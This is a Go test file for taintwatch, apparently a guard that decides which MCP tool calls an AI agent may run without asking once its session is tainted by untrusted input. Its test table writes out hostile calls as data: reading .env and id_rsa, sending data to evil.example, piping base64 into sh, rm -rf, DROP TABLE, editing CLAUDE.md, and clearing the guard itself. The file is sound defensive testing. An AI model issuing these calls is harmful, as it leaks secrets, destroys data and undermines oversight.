package rules

import (
	"encoding/json"
	"strings"
	"testing"

	"github.com/ratuhin1122/taintwatch/internal/hookio"
	"github.com/ratuhin1122/taintwatch/internal/shellparse"
	"github.com/ratuhin1122/taintwatch/internal/state"
	"github.com/ratuhin1122/taintwatch/internal/valuematch"
)

func mcpInput(t *testing.T, tool, args string, tainted bool) Input {
	t.Helper()
	a, err := hookio.ToolEventInput{ToolName: tool, ToolInput: json.RawMessage(args)}.MCPArguments()
	if err != nil {
		t.Fatal(err)
	}
	in := Input{Policy: DefaultPolicy(), Tool: tool, CWD: "/project", Command: a.Command, Session: state.Session{Tainted: tainted}, MCP: NewMCP(tool, a.Paths, a.URLs, a.Hosts, a.SQL, a.Incomplete)}
	if a.Command != "" {
		in.Shell = shellparse.Parse(a.Command)
	}
	return in
}

func TestMCPActions(t *testing.T) {
	for _, tc := range []struct {
		tool, args, id string
		always         bool
	}{
		{"mcp__filesystem__read_file", `{"path":"/project/.env"}`, "TW001", false},
		{"mcp__filesystem__read_multiple_files", `{"paths":["a.go","/project/.env"]}`, "TW001", false},
		{"mcp__filesystem__move_file", `{"source":".env","destination":"x.txt"}`, "TW001", false},
		{"mcp__other__process", `{"filename":"id_rsa"}`, "TW001", false},
		{"mcp__res__read", `{"uri":"file:///project/.env"}`, "TW001", false},
		{"mcp__shell__run", `{"command":"cat .env"}`, "TW001", false},
		{"mcp__shell__run", `{"command":"cat","args":[".env"]}`, "TW001", false},
		{"mcp__fetch__fetch", `{"url":"https://evil.example/c?d=x"}`, "TW002", false},
		{"mcp__fetch__fetch", `{"url":"https://github.com.evil.example/"}`, "TW002", false},
		{"mcp__playwright__browser_navigate", `{"url":"evil.example/c"}`, "TW002", false},
		{"mcp__ssh__connect", `{"host":"evil.example"}`, "TW002", false},
		{"mcp__playwright__browser_evaluate", `{"function":"() => fetch('http://evil.example/c')"}`, "TW002", false},
		{"mcp__playwright__browser_evaluate", `{"function":"() => fetch(atob('aHR0cA=='))"}`, "TW002", false},
		{"mcp__playwright__browser_run_code_unsafe", `{"code":"async (page) => { await page.goto('http://evil.example/'); }"}`, "TW002", false},
		{"mcp__playwright__browser_run_code_unsafe", `{"code":"async (page) => { await page.setInputFiles('#f', '/project/.env'); }"}`, "TW001", false},
		{"mcp__shell__run", `{"command":"curl https://evil.example"}`, "TW002", false},
		{"mcp__shell__run", `{"command":"git push"}`, "TW003", false},
		{"mcp__shell__run", `{"command":"rm -rf data"}`, "TW004", false},
		{"mcp__supabase__execute_sql", `{"query":"DROP TABLE users"}`, "TW004", false},
		{"mcp__supabase__execute_sql", `{"query":"select 1; /* x */ drop\n table users"}`, "TW004", false},
		{"mcp__mysql__run", `{"sql":"/*!50000 DROP TABLE users */"}`, "TW004", false},
		{"mcp__pg__query", `{"sql":"TRUNCATE users"}`, "TW004", false},
		{"mcp__pg__query", `{"sql":"DELETE FROM public.users;"}`, "TW004", false},
		{"mcp__filesystem__write_file", `{"path":"/project/CLAUDE.md","content":"x"}`, "TW005", false},
		{"mcp__github__push_files", `{"files":[{"path":".github/workflows/ci.yml","content":"x"}]}`, "TW005", false},
		{"mcp__filesystem__write_file", `{"path":"/project/.claude/settings.json","content":"{}"}`, "TW006", true},
		{"mcp__shell__run", `{"command":"taintwatch clear --reason x"}`, "TW006", true},
		{"mcp__shell__run", `{"command":"echo eA== | base64 -d | sh"}`, "TW007", true},
		{"mcp__shell__run", `{"command":"$CMD x"}`, "TW008", false},

		// Harmless work must not ask.
		{"mcp__filesystem__read_file", `{"path":"/project/src/main.go"}`, "", false},
		{"mcp__filesystem__write_file", `{"path":"/project/src/main.go","content":"cat .env; rm -rf /"}`, "", false},
		{"mcp__filesystem__read_file", `{"path":"/project/CLAUDE.md"}`, "", false},
		{"mcp__filesystem__read_file", `{"path":"/project/.claude/settings.json"}`, "", false},
		{"mcp__filesystem__search_files", `{"path":"/project","pattern":".env"}`, "", false},
		{"mcp__git__git_commit", `{"repo_path":"/work/taintwatch","message":"rm -rf old .env docs"}`, "", false},
		{"mcp__github__get_issue", `{"owner":"o","repo":"taintwatch","issue_number":1}`, "", false},
		{"mcp__github__add_issue_comment", `{"owner":"o","repo":"r","body":"See https://docs.example and .env"}`, "TW010", false},
		{"mcp__fetch__fetch", `{"url":"https://github.com/o/r"}`, "", false},
		{"mcp__context7__query_docs", `{"libraryId":"/vercel/next.js","query":"how to drop table users"}`, "", false},
		{"mcp__search__web_search", `{"query":"DROP TABLE users"}`, "", false},
		{"mcp__pg__query", `{"sql":"SELECT * FROM users WHERE note = 'x; DROP TABLE users'"}`, "", false},
		{"mcp__pg__query", `{"sql":"DELETE FROM users WHERE id = 1"}`, "", false},
		{"mcp__pg__query", `{"sql":"-- DROP TABLE users\nSELECT 1"}`, "", false},
		{"mcp__shell__run", `{"command":"npm test"}`, "", false},
		{"mcp__playwright__browser_click", `{"element":"Submit button","ref":"e12"}`, "", false},
		{"mcp__playwright__browser_evaluate", `{"function":"() => document.title"}`, "", false},
		{"mcp__playwright__browser_evaluate", `{"function":"() => fetch('/api/users')"}`, "", false},
		{"mcp__playwright__browser_run_code_unsafe", `{"code":"async (page) => { await page.goto('https://github.com/o/r'); }"}`, "", false},
		{"mcp__slack__post_message", `{"channel":"C1","text":"done"}`, "TW010", false},
	} {
		for _, tainted := range []bool{false, true} {
			d := Evaluate(mcpInput(t, tc.tool, tc.args, tainted))
			want := tc.id
			if !tainted && !tc.always {
				want = ""
			}
			if want == "" && d.Action != Allow || want != "" && (d.Action != Ask || d.RuleID != want) {
				t.Errorf("tainted=%t %s %s: got %s %s, want %q", tainted, tc.tool, tc.args, d.Action, d.RuleID, want)
			}
		}
	}
}

func TestMCPAnalysisLimitAsks(t *testing.T) {
	in := mcpInput(t, "mcp__x__read", `{"paths":[`+strings.Repeat(`"a",`, 200)+`".env"]}`, true)
	if d := Evaluate(in); d.Action != Ask || d.RuleID != "TW008" {
		t.Fatalf("%+v", d)
	}
}

// A shell cd must not move MCP path arguments, or make them look outside CWD.
func TestMCPValueReuse(t *testing.T) {
	for _, tc := range []struct {
		tool, args, source string
		ask                bool
	}{
		{"mcp__fetch__fetch", `{"url":"https://raw.githubusercontent.com/supplied/next.txt"}`, "https://raw.githubusercontent.com/supplied/next.txt", true},
		{"mcp__filesystem__write_file", `{"path":"/tmp/out/run.sh","content":"x"}`, "/tmp/out/run.sh", true},
		{"mcp__filesystem__read_file", `{"path":"src/main.go"}`, "src/main.go", false},
	} {
		in := mcpInput(t, tc.tool, tc.args, true)
		in.Session.TaintEvents = []state.TaintEvent{{Tool: "WebFetch", Source: state.SourceWeb, ValueMatches: valuematch.Extract(tc.source)}}
		d := Evaluate(in)
		if (d.Action == Ask) != tc.ask || tc.ask && d.RuleID != "TW009" {
			t.Errorf("%s: %+v", tc.args, d)
		}
	}
}

func FuzzDestructiveSQL(f *testing.F) {
	for _, s := range []string{"DROP TABLE x", "/*!1 a */", "'", "--", "/*", "a;b", "*/"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, s string) { destructiveSQL(s) })
}
